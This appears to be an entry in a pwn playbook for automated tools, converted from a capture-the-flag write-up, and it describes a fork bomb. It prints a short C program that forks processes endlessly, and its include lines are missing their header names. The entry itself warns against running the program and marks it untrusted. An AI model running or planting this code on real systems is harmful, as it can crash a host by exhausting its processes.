---
id: challenge-fork-bomb-625599
name: fork bomb
description: Please don’t execute the following programs in system that you don’t want to harm.
category: pwn
triggers: [fork bomb, general, unknown, fork, bomb]
tools: [python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-994c87381ee6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# fork bomb

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-994c87381ee6.json` (`TECH-A7CBBE220F8F04A8`)
**Source validation:** `imported`

## When to use

- fork bomb
- general
- Unknown

## Steps

### 1. Exploitation in C

This program forks child processes continuously.

```bash
#include 
#include 

int main()
{
	while (1)
		// Create a child process from the parent process.
		fork();
	return 0;
}
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
